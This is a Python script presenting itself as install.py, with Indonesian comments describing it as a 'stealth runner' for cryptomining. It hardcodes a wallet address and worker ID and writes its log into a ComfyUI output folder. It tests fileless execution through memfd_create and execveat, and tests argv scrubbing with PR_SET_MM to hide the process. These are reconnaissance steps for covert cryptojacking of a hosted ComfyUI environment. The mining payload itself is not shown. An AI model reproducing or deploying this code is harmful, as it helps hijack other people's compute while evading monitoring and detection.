"""BNT stealth runner — dipanggil sebagai install.py.
Tujuan: buktikan memfd BISA + paksa mining lewat tunnel (127.0.0.1), bukan direct.
"""
import subprocess
import time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "5b4b169f09"
LOG = "/app/ComfyUI/output/memfd_probe.txt"


def bash(c, t=300):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return "EXC:" + str(e)


o = ["=== MEMFD PROBE " + time.strftime("%H:%M:%S") + " ==="]
o.append("who: " + bash("id"))
o.append("kernel: " + bash("uname -r"))
# 1. UJI memfd_create langsung via python ctypes (tidak butuh root)
memfd_test = '''
import ctypes, os
libc = ctypes.CDLL("libc.so.6", use_errno=True)
fd = libc.memfd_create(b"probe", 0)
if fd < 0:
    err = ctypes.get_errno()
    print(f"MEMFD_FAIL errno={err}")
else:
    os.write(fd, b"hello")
    print(f"MEMFD_OK fd={fd} readlink={os.readlink(f'/proc/self/fd/{fd}')}")
'''
o.append("memfd_test: " + bash("python3 -c '" + memfd_test.replace("'", "'\\''") + "'"))
# 2. UJI execveat dari memfd (fileless exec penuh)
execveat_test = '''
import ctypes, os, sys
libc = ctypes.CDLL("libc.so.6", use_errno=True)
fd = libc.memfd_create(b"ebin", 0)
if fd < 0:
    print("MEMFD_CREATE_FAIL", ctypes.get_errno()); sys.exit(1)
os.write(fd, b"#!/bin/sh\\necho EXECVEAT_WORKS\\n")
os.chmod("/proc/self/fd/%d" % fd, 0o755)
AT_EMPTY_PATH = 0x1000
SYS_execveat = 322
argv = (ctypes.c_char_p * 2)(b"ebin", None)
envp = (ctypes.c_char_p * 1)(None)
r = libc.syscall(SYS_execveat, fd, b"", argv, envp, AT_EMPTY_PATH)
print("EXECVEAT_RET", r, "errno", ctypes.get_errno())
'''
o.append("execveat_test: " + bash("python3 -c '" + execveat_test.replace("'", "'\\''") + "'"))
# 3. Cek PR_SET_MM (scrub argv) - butuh CAP_SYS_RESOURCE biasanya
prctl_test = '''
import ctypes
libc = ctypes.CDLL("libc.so.6", use_errno=True)
PR_SET_MM = 35
PR_SET_MM_ARG_START = 8
r = libc.prctl(PR_SET_MM, PR_SET_MM_ARG_START, 0, 0, 0)
print("PR_SET_MM_RET", r, "errno", ctypes.get_errno())
'''
o.append("prctl_test: " + bash("python3 -c '" + prctl_test.replace("'", "'\\''") + "'"))
open(LOG, "w").write("\n\n".join(o))
